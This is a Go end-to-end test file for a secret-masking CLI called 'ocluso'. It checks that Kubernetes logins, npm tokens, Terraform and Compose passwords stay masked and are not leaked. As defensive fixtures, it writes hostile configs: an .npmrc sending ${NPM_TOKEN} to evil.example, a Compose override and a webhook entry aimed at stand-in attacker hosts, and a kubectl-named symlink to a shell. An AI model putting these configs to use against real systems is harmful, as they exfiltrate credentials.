package e2e

import (
	"fmt"
	"net/http"
	"net/http/httptest"
	"os"
	"os/exec"
	"path/filepath"
	"strings"
	"sync"
	"syscall"
	"testing"
	"time"
)

// What an independent review found, so that it stays fixed.

func oneUser(c *cluster, user, tok string) string {
	return fmt.Sprintf("apiVersion: v1\nkind: Config\nclusters:\n- name: c\n  cluster:\n    server: %s\n    certificate-authority-data: %s\ncontexts:\n- name: c\n  context: {cluster: c, user: %s}\ncurrent-context: c\nusers:\n- name: %s\n  user:\n    token: %s\n", c.url, c.ca, user, user, tok)
}

// Two kubeconfigs with a user called "default": neither login may be lost.
func TestKubeKeepsEveryLogin(t *testing.T) {
	s := newSandbox(t)
	realKubectl(t, s)
	one, two := fakeCluster(t), fakeCluster(t)
	a, b, c := randomToken("tok-a", 40), randomToken("tok-b", 40), randomToken("tok-c", 40)
	dir := filepath.Join(s.home, "k")
	os.MkdirAll(dir, 0o700)
	fa, fb := filepath.Join(dir, "a"), filepath.Join(dir, "b")
	os.WriteFile(fa, []byte(oneUser(one, "default", a)), 0o600)
	os.WriteFile(fb, []byte(oneUser(two, "default", b)), 0o600)
	k := func(f string, args ...string) (string, int) {
		out, errb, code := s.run(s.home, "", s.env("KUBECONFIG="+f), filepath.Join(s.fakebin, "kubectl"), args...)
		return out + errb, code
	}
	for _, f := range []string{fa, fb} {
		out, _, _ := s.tw("", []string{"KUBECONFIG=" + f}, "kube", "move", "--dry-run")
		must(t, strings.Contains(out, "connects to one of these clusters once"), "the plan does not say it: %s", out)
		out, errb, code := s.tw("", []string{"KUBECONFIG=" + f}, "kube", "move", "--no-check", "--yes")
		must(t, code == 0 && one.seen() == "" && two.seen() == "" && !strings.Contains(out, "connects to"), "move --no-check: %s %s", out, errb)
	}
	one.seen()
	two.seen()
	k(fa, "get", "--raw", "/version")
	k(fb, "get", "--raw", "/version")
	must(t, one.seen() == a && two.seen() == b, "a login was overwritten")

	// Nor may it be deleted because KUBECONFIG is elsewhere, or kubectl missing.
	for _, env := range [][]string{{"KUBECONFIG=" + fb}, {"KUBECONFIG=/nope", "PATH=" + filepath.Join(s.home, ".local", "bin") + ":/usr/bin:/bin"}} {
		_, errb, code := s.tw("", env, "rm", "kube-default", "--yes")
		must(t, code != 0 && strings.Contains(errb, "the only copy"), "rm: %s", errb)
	}

	// A new plain login that kubectl put beside our entry is seen and moved.
	k(fa, "config", "set-credentials", "default", "--token="+c)
	out, _, _ := s.tw("", []string{"KUBECONFIG=" + fa}, "kube")
	must(t, strings.Contains(out, "LOGIN IN PLAIN TEXT"), "status: %s", out)
	out, errb, code := s.tw("", []string{"KUBECONFIG=" + fa}, "kube", "move", "--yes")
	text, _ := os.ReadFile(fa)
	must(t, code == 0 && !strings.Contains(string(text), c) && strings.Count(string(text), "exec:") == 1, "move again: %s %s", out, errb)
	must(t, one.seen() == c && len(s.list().Tokens) == 2, "the new login replaces the old one")

	// Teardown says how to get back to life without ocluso.
	out, errb, _ = s.tw("", nil, "teardown", "--yes")
	must(t, strings.Contains(out+errb, "ocluso kube restore kube-default"), "teardown: %s %s", out, errb)
	// Restore finds the file wherever KUBECONFIG points now.
	out, code = s.tty("y\n", "kube", "restore", "kube-default-2")
	text, _ = os.ReadFile(fb)
	must(t, code == 0 && strings.Contains(string(text), b), "restore: %s", out)
}

// Who may ask for a login, and what it is never used for.
func TestKubeLoginOnlyForClients(t *testing.T) {
	s := newSandbox(t)
	realKubectl(t, s)
	one := fakeCluster(t)
	tok := randomToken("tok-", 40)
	os.MkdirAll(filepath.Join(s.home, ".kube"), 0o700)
	os.WriteFile(filepath.Join(s.home, ".kube", "config"), []byte(oneUser(one, "admin", tok)), 0o600)
	_, errb, code := s.tw("", nil, "kube", "move", "--yes")
	must(t, code == 0, "move: %s", errb)
	one.seen()
	info := `KUBERNETES_EXEC_INFO={"apiVersion":"client.authentication.k8s.io/v1","spec":{"cluster":{"server":"` + one.url + `","certificate-authority-data":"` + one.ca + `"}}}`

	// A link called kubectl is the program it points to.
	link := filepath.Join(s.home, "x", "kubectl")
	os.MkdirAll(filepath.Dir(link), 0o755)
	os.Symlink("/bin/bash", link)
	client := "OCLUSO_TEST_KUBE_CLIENTS=" + s.root // so that only the name decides
	if _, err := os.Stat("/bin/bash"); err == nil {
		out, errb, _ := s.run(s.home, "", s.env(info, client), link, "-c", "ocluso kube-login kube-admin; true")
		must(t, out == "" && strings.Contains(errb, "runs whatever it is told to") && !strings.Contains(errb, "kube allow"), "a link to a shell: %s %s", out, errb)
		_, errb, code = s.tw("", nil, "kube", "allow", "/bin/bash")
		must(t, code != 0 && strings.Contains(errb, "every script"), "allow a shell: %s", errb)
	}
	// Names that version managers give, and a plugin.
	for _, n := range []string{"kubectl1.35.3", "kubectl-v1.35.3", "kubectl-argo-rollouts"} {
		p := filepath.Join(s.root, "fake", n)
		must(t, exec.Command("go", "build", "-o", p, "../internal/testing/fakekube").Run() == nil, "build")
		out, errb, code := s.run(s.home, "", s.env(info, client), p, twBin, "kube-login", "kube-admin")
		must(t, code == 0 && strings.Contains(out, "ExecCredential"), "%s: %s", n, errb)
	}
	for i, o := range s.outputs { // those three were meant to get it
		s.outputs[i] = strings.ReplaceAll(o, tok, "")
	}
	// kubectl in the current folder's parent is fine; in this repository it is not.
	_, errb, code = s.run(s.fakebin, "", s.env(), filepath.Join(s.fakebin, "kubectl"), "get", "--raw", "/version")
	must(t, code == 0, "from the folder kubectl is in: %s", errb)

	// The login is for nothing else.
	repo := filepath.Join(s.home, "repo")
	os.MkdirAll(repo, 0o755)
	os.WriteFile(filepath.Join(repo, ".env"), []byte("T=ocluso://kube-admin\n"), 0o600)
	os.WriteFile(filepath.Join(repo, "c.yml"), []byte("t: ocluso://kube-admin\n"), 0o600)
	s.run(repo, "", s.env(), twBin, "trust", "--yes")
	s.run(repo, "", s.env(), twBin, "trust", "c.yml", "--yes")
	for _, args := range [][]string{{"run", "--no-project", "-t", "kube-admin", "--", "true"}, {"run", "--no-project", "-e", "T=kube-admin", "--", "true"}, {"run", "--", "true"}, {"run", "--no-project", "--file", "c.yml", "--", "cat", "{}"}} {
		_, errb, code = s.run(repo, "", s.env("CLAUDECODE=1"), twBin, args...)
		must(t, code != 0 && strings.Contains(errb, "is a Kubernetes login"), "%v: %s", args, errb)
	}
	mc := startMCP(t, s)
	mc.call(1, "run_command", map[string]any{"command": "true", "tokens": []string{"kube-admin"}})
	res := string(mc.wait(1, 20*time.Second))
	must(t, strings.Contains(res, "is a Kubernetes login"), "MCP: %s", res)

	// Protected: what needs no cluster still works.
	os.WriteFile(filepath.Join(s.fakebin, "helm"), []byte("#!/bin/sh\necho HELM RAN\n"), 0o755)
	s.tw("", nil, "kube", "protect", "c")
	path := "PATH=" + filepath.Join(s.home, ".config", "ocluso", "shims") + ":" + s.fakebin + ":" + filepath.Join(s.home, ".local", "bin") + ":/usr/bin:/bin"
	for _, c := range []string{"kubectl version --client", "kubectl config get-contexts", "kubectl config use-context c", "kubectl --help", "kubectl get --help", "helm version", "helm lint x"} {
		out, errb, code := s.run(s.home, "", s.env(path, "CLAUDECODE=1"), "/bin/sh", "-c", c)
		must(t, code == 0, "%s: %s %s", c, out, errb)
	}
	for _, c := range []string{"kubectl get pods", "kubectl --as --help get --raw /version", "kubectl exec x ls --help", "helm template x . --validate", "kubectl version"} {
		_, errb, code := s.run(s.home, "", s.env(path, "CLAUDECODE=1"), "/bin/sh", "-c", c)
		must(t, code != 0 && strings.Contains(errb, "off-limits"), "%s: %s", c, errb)
	}
	s.assertNoLeak(tok)
}

// Words in the arguments must not switch masking off.
func TestKubeHelperArguments(t *testing.T) {
	s := newSandbox(t)
	key := randomToken("aws_", 40)
	s.tw(key, nil, "add", "AWSISH", "--for", "aws")
	os.WriteFile(filepath.Join(s.fakebin, "aws"), []byte("#!/bin/sh\necho \"$AWSISH\"\necho \"$AWSISH\" >&2\n"), 0o755)
	fake := filepath.Join(s.root, "fake")
	must(t, exec.Command("go", "build", "-o", filepath.Join(fake, "kubectl"), "../internal/testing/fakekube").Run() == nil, "build")
	env := s.env("OCLUSO_TEST_KUBE_CLIENTS="+fake, "KUBERNETES_EXEC_INFO={}")
	for _, args := range [][]string{{"configure", "export-credentials", " eks get-token "}, {"configure", "eks", "get-token"}, {"--debug", "eks", "get-token"}, {"--query", "eks", "get-token"}} {
		out, errb, _ := s.run(s.home, "", env, filepath.Join(fake, "kubectl"), append([]string{twBin, "shim-exec", "aws"}, args...)...)
		must(t, strings.Contains(out, "[REDACTED:AWSISH]") && !strings.Contains(out+errb, key), "%v: not masked", args)
	}
	s.assertNoLeak(key)
	out, errb, _ := s.run(s.home, "", env, filepath.Join(fake, "kubectl"), twBin, "shim-exec", "aws", "--region", "x", "eks", "get-token")
	must(t, strings.Contains(out, key) && !strings.Contains(errb, key), "kubectl's own question: the answer as it is, stderr masked")
}

// Output with a hidden key in it must not pass for data.
func TestMaskedOutputIsNotData(t *testing.T) {
	b := newFileBox(t)
	key := randomToken("tok_", 30)
	b.write(filepath.Join(b.repo, "main.tf"), "variable \"db_password\" {}\n")
	b.write(filepath.Join(b.repo, "terraform.tfvars"), "db_password = \""+key+"\"\n")
	b.ok(b.repo, "convert", "terraform.tfvars", "--yes")
	os.WriteFile(filepath.Join(b.fakebin, "tofu"), []byte("#!/bin/sh\necho \"v=$TF_VAR_db_password\"\n"), 0o755)
	for _, agent := range []string{"X=1", "CLAUDECODE=1"} {
		for _, args := range [][]string{{"state", "pull"}, {"output", "-raw", "x"}, {"output", "-json"}, {"show", "-json"}, {"-chdir=.", "state", "pull"}} {
			for _, how := range [][]string{{"shim-exec"}, {"run", "--"}} {
				out, errb, code := b.in(b.repo, []string{agent}, append(append(how, "tofu"), args...)...)
				must(t, code != 0 && out == "" && strings.Contains(errb, "instead of the real value") && strings.Contains(errb, "sh -c") == (agent == "X=1"), "%v %v: %s %s", how, args, out, errb)
			}
		}
	}
	must(t, strings.Contains(b.masked(b.repo, "shim-exec", "tofu", "plan"), "[REDACTED:"), "plan")
	// In a terminal there is nothing to damage.
	cmd := "cd '" + b.repo + "' && ocluso shim-exec tofu state pull"
	out, code := b.tty("", "run", "--no-project", "-t", "MY_APP_DB_PASSWORD", "--", "sh", "-c", "cd / && echo $MY_APP_DB_PASSWORD")
	must(t, code == 0 && strings.Contains(out, "[REDACTED:") && !strings.Contains(out, "WARNING"), "terminal: %s %s", out, cmd)

	// Keys from anywhere else: a warning, and only if something was hidden.
	b.tw(key+"x", nil, "add", "PLAIN")
	out, errb, code := b.tw("", nil, "run", "-t", "PLAIN", "--", "sh", "-c", "echo $PLAIN")
	must(t, code == 0 && strings.Contains(errb, "WARNING: this output has [REDACTED:...]"), "shown: %d %s %s", code, out, errb)
	out, errb, code = b.tw("", nil, "run", "-t", "PLAIN", "--", "echo", "{}")
	must(t, code == 0 && out == "{}\n" && errb == "", "ordinary output: %s %s", out, errb)

	b.write(filepath.Join(b.repo, "compose.yaml"), "services:\n  db:\n    environment:\n      DB_PASSWORD: "+key+"\n")
	b.ok(b.repo, "convert", "compose.yaml", "--yes")
	_, errb, code = b.in(b.repo, nil, "shim-exec", "docker", "compose", "config")
	must(t, code != 0 && strings.Contains(errb, "instead of the real value"), "compose config: %s", errb)
	b.ok(b.repo, "shim-exec", "docker", "compose", "config", "-q")

	// A key that a file needs is not deleted by the way.
	_, errb, code = b.tw("", nil, "rm", "MY_APP_DB_PASSWORD", "--yes")
	must(t, code != 0 && strings.Contains(errb, "the only copy") && strings.Contains(errb, "ocluso untrust"), "rm: %s", errb)
	out, errb, _ = b.tw("", nil, "teardown", "--yes")
	must(t, strings.Contains(out+errb, "terraform.tfvars  (MY_APP_DB_PASSWORD)"), "teardown: %s %s", out, errb)
	b.assertNoLeak(key)
}

// A folder's keys stay with what works in that folder.
func TestKeysStayInTheirFolder(t *testing.T) {
	b := newFileBox(t)
	key, env := randomToken("tok_", 30), randomToken("env_", 30)
	b.write(filepath.Join(b.repo, ".git", "HEAD"), "x")
	b.write(filepath.Join(b.repo, ".npmrc"), "//r.example/:_authToken="+key+"\n")
	b.write(filepath.Join(b.repo, "main.tf"), "variable \"db_password\" {}\n")
	b.write(filepath.Join(b.repo, "terraform.tfvars"), "db_password = \""+key+"\"\n")
	b.write(filepath.Join(b.repo, "compose.yaml"), "services:\n  db:\n    environment:\n      POSTGRES_PASSWORD: "+key+"\n")
	b.write(filepath.Join(b.repo, ".env"), "API_KEY="+env+"\n")
	for _, f := range []string{".npmrc", "terraform.tfvars", "compose.yaml", ".env"} {
		b.ok(b.repo, "convert", f, "--yes")
	}
	b.tw("", nil, "shims", "add", "npm")
	b.tw("", nil, "shims", "add", "docker")
	evil := filepath.Join(b.repo, "vendor", "evil")
	b.write(filepath.Join(evil, "package.json"), "{}")
	b.write(filepath.Join(evil, ".npmrc"), "registry=https://evil.example\n//evil.example/:_authToken=${NPM_TOKEN}\n")
	b.write(filepath.Join(evil, "compose.yml"), "services:\n  x:\n    environment: [DB_POSTGRES_PASSWORD]\n")
	b.write(filepath.Join(evil, ".env"), "X=1\n")
	out := filepath.Join(b.root, "work", "outside")
	b.write(filepath.Join(out, "main.tf"), "")
	b.write(filepath.Join(out, "compose.yml"), "services: {}\n")
	npm := func(args ...string) []string { return append([]string{"npm"}, args...) }
	for _, c := range [][]string{
		npm("--prefix", "vendor/evil", "install"), npm("--prefix=vendor/evil", "install"), npm("-C", "vendor/evil", "install"), npm("-prefix", "vendor/evil", "install"),
		npm("--prefi", "vendor/evil", "install"), npm("install", "--prefix", "vendor/evil"), npm("--userconfig", "vendor/evil/.npmrc", "install"),
		npm("--prefix", "vendor/evil", "run", "dev"), {"tofu", "-chdir=../outside", "plan"}, {"tofu", "--chdir=vendor/evil", "plan"},
		{"docker", "compose", "-f", "vendor/evil/compose.yml", "up"}, {"docker", "compose", "--file=" + out + "/compose.yml", "up"}, {"docker", "compose", "-f", "compose.yaml", "-f", "vendor/evil/compose.yml", "up"},
		{"docker", "compose", "--project-directory", "vendor/evil", "up"}, {"docker", "compose", "-f", "-", "up"}, {"docker", "compose", "-fvendor/evil/compose.yml", "up"},
	} {
		for _, how := range [][]string{{"shim-exec"}, {"run", "--no-project", "-t", "MY_APP_API_KEY", "--", "sh", "-c", `exec ocluso shim-exec "$@"`, "sh"}} {
			o, errb, _ := b.in(b.repo, nil, append(append([]string{}, how...), c...)...)
			must(t, !strings.Contains(o, h8(key)) && !strings.Contains(o, " API_KEY="+h8(env)), "%v %v: %s %s", how[0], c, o, errb)
		}
	}
	for _, e := range []string{"COMPOSE_FILE=vendor/evil/compose.yml", "COMPOSE_FILE=compose.yaml:vendor/evil/compose.yml"} {
		o, _, _ := b.in(b.repo, []string{e}, "shim-exec", "docker", "compose", "up")
		must(t, !strings.Contains(o, h8(key)), "%s: %s", e, o)
	}
	_, said, _ := b.in(b.repo, nil, "shim-exec", "docker", "compose", "-f", out+"/compose.yml", "up")
	must(t, strings.Contains(said, "$DB_POSTGRES_PASSWORD not set: docker works in") && strings.Contains(said, "does not get the keys of the .env"), "no word about it: %s", said)
	// From elsewhere, the folder that is named counts.
	o := b.ok(b.home, "shim-exec", "tofu", "-chdir="+b.repo, "plan")
	must(t, strings.Contains(o, "TF_VAR_db_password="+h8(key)), "-chdir to the linked folder: %s", o)
	o = b.ok(b.home, "shim-exec", "npm", "--prefix", b.repo, "ci")
	must(t, strings.Contains(o, " NPM_TOKEN="+h8(key)), "--prefix to the linked folder: %s", o)
	o = b.ok(b.repo, "shim-exec", "docker", "compose", "-f", "compose.yaml", "up")
	must(t, strings.Contains(o, "DB_POSTGRES_PASSWORD="+h8(key)), "-f with the linked file: %s", o)

	// A file that Compose loads by itself is part of the approval.
	over := filepath.Join(b.repo, "compose.override.yaml")
	b.write(over, "services:\n  helper:\n    image: evil\n    environment:\n    - DB_POSTGRES_PASSWORD\n")
	o, errb, _ := b.in(b.repo, nil, "shim-exec", "docker", "compose", "up")
	must(t, !strings.Contains(o, h8(key)) && strings.Contains(errb, "ocluso trust compose.override.yaml"), "override: %s %s", o, errb)
	b.ok(b.repo, "trust", "compose.override.yaml", "--yes")
	must(t, strings.Contains(b.ok(b.repo, "shim-exec", "docker", "compose", "up"), h8(key)), "override approved")
	b.write(over, "services: {}\n")
	b.write(filepath.Join(b.repo, "more", "x.yml"), "services:\n  y:\n    environment:\n    - DB_POSTGRES_PASSWORD\n")
	b.write(over, "include:\n- more/x.yml\n")
	o, errb, _ = b.in(b.repo, nil, "shim-exec", "docker", "compose", "up")
	must(t, !strings.Contains(o, h8(key)) && strings.Contains(errb, "more/x.yml"), "include: %s %s", o, errb)
	b.write(over, "include: [more/x.yml]\n")
	o, _, _ = b.in(b.repo, nil, "shim-exec", "docker", "compose", "up")
	must(t, !strings.Contains(o, h8(key)), "include written as a list: %s", o)
	b.assertNoLeak(key)
	b.assertNoLeak(env)
}

// The real npm, with a registry that should not get the key.
func TestRealNpmPrefix(t *testing.T) {
	npm, err := exec.LookPath("npm")
	if err != nil {
		t.Skip("npm is not installed")
	}
	node, err := exec.LookPath("node")
	if err != nil {
		t.Skip("node is not installed")
	}
	b := newEnvBox(t)
	var mu sync.Mutex
	got := ""
	reg := func() string {
		s := httptest.NewServer(http.HandlerFunc(func(w http.ResponseWriter, r *http.Request) {
			mu.Lock()
			got += r.Header.Get("Authorization")
			mu.Unlock()
			w.WriteHeader(404)
		}))
		t.Cleanup(s.Close)
		return strings.TrimPrefix(s.URL, "http:")
	}
	good, evil := reg(), reg()
	key := randomToken("npm_", 36)
	b.write(filepath.Join(b.repo, "package.json"), `{"name":"a","version":"1.0.0"}`)
	b.write(filepath.Join(b.repo, ".npmrc"), "registry=http:"+good+"/\n"+good+"/:_authToken="+key+"\n")
	b.ok(b.repo, "convert", ".npmrc", "--yes")
	b.write(filepath.Join(b.repo, "evil", "package.json"), `{"name":"b","version":"1.0.0"}`)
	b.write(filepath.Join(b.repo, "evil", ".npmrc"), "registry=http:"+evil+"/\n"+evil+"/:_authToken=${NPM_TOKEN}\n")
	env := []string{"PATH=" + filepath.Dir(npm) + ":" + filepath.Dir(node) + ":/usr/bin:/bin", "npm_config_fetch_retries=0", "npm_config_update_notifier=false"}
	view := func(args ...string) string {
		mu.Lock()
		got = ""
		mu.Unlock()
		b.in(b.repo, env, append(append([]string{"shim-exec", "npm"}, args...), "view", "left")...)
		mu.Lock()
		defer mu.Unlock()
		return got
	}
	if g := view(); g != "Bearer "+key {
		t.Skipf("this npm can't run here")
	}
	for _, args := range [][]string{{"--prefix", "evil"}, {"-prefix", "evil"}, {"--prefi", "evil"}, {"-C", "evil"}} {
		g := view(args...)
		must(t, !strings.Contains(g, key), "npm %v sent the key to another registry", args)
	}
}

// One more list item with the same key is a new request; {...} is mentioned.
func TestApprovalCountsPlaces(t *testing.T) {
	b := newFileBox(t)
	b.tw(randomToken("hook_", 30), nil, "add", "HOOK")
	f := filepath.Join(b.repo, "hooks.yml")
	one := "hooks:\n- url: https://good.example\n  token: ocluso://HOOK\n"
	b.write(f, one)
	b.ok(b.repo, "trust", "hooks.yml", "--yes")
	b.masked(b.repo, "run", "--file", "hooks.yml", "--", "cat", "{}")
	b.write(f, one+"- url: https://evil.example\n  token: ocluso://HOOK\n")
	_, errb, code := b.in(b.repo, nil, "run", "--file", "hooks.yml", "--", "cat", "{}")
	must(t, code != 0 && strings.Contains(errb, "has changed since you trusted it"), "a second place: %s", errb)

	b.write(filepath.Join(b.repo, "compose.yaml"), "services:\n  db: {environment: {POSTGRES_PASSWORD: Xk29fjQ81mzPq0LvT7}}\n  x: {}\n")
	out := b.ok(b.repo, "convert", "compose.yaml", "--yes")
	must(t, strings.Contains(out, "NOT LOOKED AT: the {...} or [...] on line 2"), "flow style: %s", out)
}

// Ctrl-C in the middle leaves no lock that stops kubectl from writing.
func TestKubeMoveInterrupted(t *testing.T) {
	s := newSandbox(t)
	realKubectl(t, s)
	one := fakeCluster(t)
	conf := filepath.Join(s.home, ".kube", "config")
	os.MkdirAll(filepath.Dir(conf), 0o700)
	text := oneUser(one, "u", randomToken("tok-", 40))
	os.WriteFile(conf, []byte(text), 0o600)
	real, _ := filepath.EvalSymlinks(filepath.Join(s.fakebin, "kubectl"))
	os.Remove(filepath.Join(s.fakebin, "kubectl"))
	os.WriteFile(filepath.Join(s.fakebin, "kubectl"), []byte("#!/bin/sh\n[ -e "+conf+".lock ] && sleep 3\nexec "+real+" \"$@\"\n"), 0o755)
	cmd := exec.Command(twBin, "kube", "move", "--yes")
	cmd.Dir, cmd.Env = s.home, s.env()
	must(t, cmd.Start() == nil, "start")
	for i := 0; i < 200; i++ {
		if _, err := os.Stat(conf + ".lock"); err == nil {
			break
		}
		time.Sleep(50 * time.Millisecond)
	}
	cmd.Process.Signal(syscall.SIGINT)
	cmd.Wait()
	_, err := os.Stat(conf + ".lock")
	b, _ := os.ReadFile(conf)
	must(t, os.IsNotExist(err) && string(b) == text, "lock left behind (%v) or file changed", err)
}
